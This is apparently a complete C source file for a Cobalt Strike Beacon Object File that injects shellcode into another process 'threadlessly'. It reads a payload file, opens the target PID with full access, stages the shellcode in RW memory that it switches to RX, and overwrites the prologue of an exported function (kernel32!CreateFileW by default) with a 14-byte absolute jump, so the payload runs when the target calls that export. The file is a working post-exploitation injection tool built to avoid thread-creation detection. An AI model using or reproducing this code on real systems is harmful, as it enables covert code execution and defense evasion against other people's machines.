/*
 * bof-threadless-inject <pid> <shellcode-file> [module] [export]
 *
 * Threadless remote injection by overwriting an exported function prologue
 * in the target process with a 14-byte absolute jump to injected shellcode:
 *
 *     ff 25 00 00 00 00 <target64>      jmp qword ptr [rip+0]
 *
 * The shellcode is written to a private PAGE_READWRITE allocation which is
 * then switched to PAGE_EXECUTE_READ (never RWX).  No remote thread is
 * created; execution begins only when the target process (or another thread
 * in it) calls the patched export.  Defaults: kernel32.dll!CreateFileW.
 *
 * This is a one-way patch for the life of the target process: the original
 * prologue bytes are saved and printed, but not restored automatically.
 * Choose a rarely used export or a disposable lab process.
 */
#include "beacon.h"
#include "bofdefs.h"
#include "helpers.h"

typedef struct _BOF_REMOTE_EXPORT {
    ULONG_PTR module_base;
    DWORD     module_size;
    ULONG_PTR export_addr;
    char      module_name[MAX_MODULE_NAME32 + 1];
} BOF_REMOTE_EXPORT;

static int rpm(HANDLE hp, ULONG_PTR addr, void *buf, SIZE_T len)
{
    SIZE_T got = 0;
    if (!KERNEL32$ReadProcessMemory(hp, (LPCVOID)addr, buf, len, &got))
        return -1;
    return got == len ? 0 : -1;
}

static int remote_module_base(DWORD pid, const char *module,
                              ULONG_PTR *base, DWORD *size, char *found)
{
    HANDLE snap;
    MODULEENTRY32 me;
    int ok = 0;

    snap = KERNEL32$CreateToolhelp32Snapshot(TH32CS_SNAPMODULE |
                                             TH32CS_SNAPMODULE32, pid);
    if (snap == INVALID_HANDLE_VALUE) return -1;

    bof_memzero(&me, sizeof(me));
    me.dwSize = sizeof(me);
    if (KERNEL32$Module32First(snap, &me)) {
        do {
            if (bof_stricmp(me.szModule, module) == 0) {
                *base = (ULONG_PTR)me.modBaseAddr;
                *size = me.modBaseSize;
                bof_strncpy(found, me.szModule, MAX_MODULE_NAME32);
                found[MAX_MODULE_NAME32] = 0;
                ok = 1;
                break;
            }
        } while (KERNEL32$Module32Next(snap, &me));
    }
    KERNEL32$CloseHandle(snap);
    return ok ? 0 : -1;
}

static int remote_export(HANDLE hp, ULONG_PTR base, DWORD msize,
                         const char *name, ULONG_PTR *out_addr)
{
    IMAGE_DOS_HEADER dos;
    IMAGE_NT_HEADERS64 nt;
    IMAGE_DATA_DIRECTORY *dir;
    IMAGE_EXPORT_DIRECTORY ed;
    ULONG_PTR exp_addr;
    DWORD i;
    DWORD names_rva, ords_rva, funcs_rva;
    int found = 0;

    if (msize < 0x1000) return -1;
    if (rpm(hp, base, &dos, sizeof(dos)) != 0) return -1;
    if (dos.e_magic != IMAGE_DOS_SIGNATURE || dos.e_lfanew <= 0 ||
        dos.e_lfanew > 0x100000) return -1;
    if (rpm(hp, base + (DWORD)dos.e_lfanew, &nt, sizeof(nt)) != 0)
        return -1;
    if (nt.Signature != IMAGE_NT_SIGNATURE ||
        nt.OptionalHeader.Magic != IMAGE_NT_OPTIONAL_HDR64_MAGIC)
        return -1;

    dir = &nt.OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
    if (!dir->VirtualAddress || !dir->Size) return -1;
    exp_addr = base + dir->VirtualAddress;
    if (rpm(hp, exp_addr, &ed, sizeof(ed)) != 0) return -1;
    if (ed.NumberOfNames > 65536 || ed.NumberOfFunctions > 65536)
        return -1;

    names_rva = ed.AddressOfNames;
    ords_rva = ed.AddressOfNameOrdinals;
    funcs_rva = ed.AddressOfFunctions;
    if (!names_rva || !ords_rva || !funcs_rva) return -1;

    for (i = 0; i < ed.NumberOfNames; i++) {
        DWORD nrva = 0, frva = 0;
        WORD ord = 0;
        char nbuf[160];
        SIZE_T got = 0;

        if (rpm(hp, base + names_rva + (ULONG_PTR)i * 4,
                &nrva, sizeof(nrva)) != 0)
            continue;
        if (!nrva || nrva >= msize) continue;
        bof_memzero(nbuf, sizeof(nbuf));
        if (!KERNEL32$ReadProcessMemory(hp, (LPCVOID)(base + nrva),
                                        nbuf, sizeof(nbuf) - 1, &got) ||
            got == 0)
            continue;
        nbuf[sizeof(nbuf) - 1] = 0;
        if (bof_strcmp(nbuf, name) != 0) continue;

        if (rpm(hp, base + ords_rva + (ULONG_PTR)i * 2,
                &ord, sizeof(ord)) != 0)
            break;
        if ((DWORD)ord >= ed.NumberOfFunctions) break;
        if (rpm(hp, base + funcs_rva + (ULONG_PTR)ord * 4,
                &frva, sizeof(frva)) != 0)
            break;
        if (!frva || frva >= msize) break;
        *out_addr = base + frva;
        found = 1;
        break;
    }
    return found ? 0 : -1;
}

void go(char *args, int alen)
{
    datap parser;
    int pid;
    char *path, *module = (char *)"kernel32.dll", *export = (char *)"CreateFileW";
    int plen = 0, mlen = 0, elen = 0;
    unsigned char *sc = NULL;
    unsigned int sclen = 0;
    HANDLE hp = NULL;
    BOF_REMOTE_EXPORT re;
    LPVOID remote = NULL;
    SIZE_T wrote = 0, rsize;
    DWORD old = 0, back = 0;
    unsigned char jump[14];
    unsigned char orig[14];
    ULONG_PTR target;

    BeaconDataParse(&parser, args, alen);
    pid = BeaconDataInt(&parser);
    path = BeaconDataExtract(&parser, &plen);
    module = BeaconDataExtract(&parser, &mlen);
    export = BeaconDataExtract(&parser, &elen);
    if (pid <= 0 || !path || !path[0]) {
        BeaconPrintf(CALLBACK_ERROR,
                     "usage: threadless-inject <pid> <shellcode-file> "
                     "[module] [export]\n");
        return;
    }
    if (!module || !module[0]) module = (char *)"kernel32.dll";
    if (!export || !export[0]) export = (char *)"CreateFileW";

    if (bof_read_file(path, &sc, &sclen) != 0) {
        bof_error_text("shellcode", "cannot read the payload file");
        bof_error_context("path", path);
        return;
    }
    if (sclen < 16) {
        BeaconPrintf(CALLBACK_ERROR, "payload is too small (%u bytes)\n",
                     sclen);
        KERNEL32$VirtualFree(sc, 0, MEM_RELEASE);
        return;
    }

    hp = KERNEL32$OpenProcess(PROCESS_ALL_ACCESS, FALSE, (DWORD)pid);
    if (!hp) {
        bof_error_win32("OpenProcess", KERNEL32$GetLastError(),
                        "cannot open the target process");
        bof_error_num("pid", (unsigned long long)pid);
        KERNEL32$VirtualFree(sc, 0, MEM_RELEASE);
        return;
    }

    bof_memzero(&re, sizeof(re));
    if (remote_module_base((DWORD)pid, module, &re.module_base,
                           &re.module_size, re.module_name) != 0) {
        bof_error_win32("Module32First/Next", KERNEL32$GetLastError(),
                        "target module is not loaded in that process");
        bof_error_context("module", module);
        goto done;
    }
    if (remote_export(hp, re.module_base, re.module_size, export,
                      &target) != 0) {
        bof_error_text("remote export lookup",
                       "export not found or PE headers unreadable");
        bof_error_context("export", export);
        bof_error_context("module", re.module_name);
        goto done;
    }
    re.export_addr = target;

    BeaconPrintf(CALLBACK_OUTPUT,
                 "================ Threadless export-hijack injection ================\n");
    BeaconPrintf(CALLBACK_OUTPUT,
                 "[*] target PID %d, module %s @ 0x%llx (0x%lx bytes)\n",
                 pid, re.module_name, (unsigned long long)re.module_base,
                 (unsigned long)re.module_size);
    BeaconPrintf(CALLBACK_OUTPUT,
                 "[*] export %s!%s @ 0x%llx\n",
                 re.module_name, export, (unsigned long long)target);

    if (rpm(hp, target, orig, sizeof(orig)) != 0) {
        bof_error_win32("ReadProcessMemory(export)", KERNEL32$GetLastError(),
                        "cannot read the export prologue");
        goto done;
    }
    if (orig[0] == 0xff && orig[1] == 0x25 && orig[2] == 0x00 &&
        orig[3] == 0x00 && orig[4] == 0x00 && orig[5] == 0x00) {
        BeaconPrintf(CALLBACK_OUTPUT,
                     "[!] export already starts with an absolute jump; "
                     "refusing to chain another patch\n");
        goto done;
    }

    remote = KERNEL32$VirtualAllocEx(hp, NULL, (SIZE_T)sclen,
                MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!remote) {
        bof_error_win32("VirtualAllocEx", KERNEL32$GetLastError(),
                        "cannot allocate RW shellcode buffer in the target");
        goto done;
    }
    if (!KERNEL32$WriteProcessMemory(hp, remote, sc, (SIZE_T)sclen,
                                     &wrote) || wrote != (SIZE_T)sclen) {
        bof_error_win32("WriteProcessMemory", KERNEL32$GetLastError(),
                        "cannot write the shellcode into the target");
        goto done;
    }
    rsize = (SIZE_T)sclen;
    if (!KERNEL32$VirtualProtectEx(hp, remote, rsize,
                                   PAGE_EXECUTE_READ, &old)) {
        bof_error_win32("VirtualProtectEx(shellcode)",
                        KERNEL32$GetLastError(),
                        "cannot switch the shellcode buffer to RX");
        goto done;
    }

    jump[0] = 0xff; jump[1] = 0x25;
    jump[2] = 0x00; jump[3] = 0x00; jump[4] = 0x00; jump[5] = 0x00;
    bof_memcpy(jump + 6, &remote, sizeof(remote));

    if (!KERNEL32$VirtualProtectEx(hp, (LPVOID)target, sizeof(jump),
                                   PAGE_EXECUTE_READWRITE, &old)) {
        bof_error_win32("VirtualProtectEx(export)", KERNEL32$GetLastError(),
                        "cannot make the export prologue writable");
        goto done;
    }
    if (!KERNEL32$WriteProcessMemory(hp, (LPVOID)target, jump,
                                     sizeof(jump), &wrote) ||
        wrote != sizeof(jump)) {
        (void)KERNEL32$VirtualProtectEx(hp, (LPVOID)target, sizeof(jump),
                                        old, &back);
        bof_error_win32("WriteProcessMemory(export)", KERNEL32$GetLastError(),
                        "cannot overwrite the export prologue");
        goto done;
    }
    (void)KERNEL32$VirtualProtectEx(hp, (LPVOID)target, sizeof(jump),
                                    old, &back);
    (void)KERNEL32$FlushInstructionCache(hp, (LPCVOID)target, sizeof(jump));

    BeaconPrintf(CALLBACK_OUTPUT,
                 "[*] original prologue: %02x %02x %02x %02x %02x %02x "
                 "%02x %02x %02x %02x %02x %02x %02x %02x\n",
                 orig[0], orig[1], orig[2], orig[3], orig[4], orig[5],
                 orig[6], orig[7], orig[8], orig[9], orig[10], orig[11],
                 orig[12], orig[13]);
    BeaconPrintf(CALLBACK_OUTPUT,
                 "[+] %u byte(s) staged at 0x%llx (RW -> RX), not started\n",
                 sclen, (unsigned long long)(ULONG_PTR)remote);
    BeaconPrintf(CALLBACK_OUTPUT,
                 "[+] %s!%s prologue patched with 14-byte absolute jump\n",
                 re.module_name, export);
    BeaconPrintf(CALLBACK_OUTPUT,
                 "[*] execution is threadless: shellcode runs when the target "
                 "calls this export\n");
    BeaconPrintf(CALLBACK_OUTPUT,
                 "[!] one-way patch for the process lifetime; no remote "
                 "thread was created\n");

done:
    if (hp) KERNEL32$CloseHandle(hp);
    if (sc) KERNEL32$VirtualFree(sc, 0, MEM_RELEASE);
}
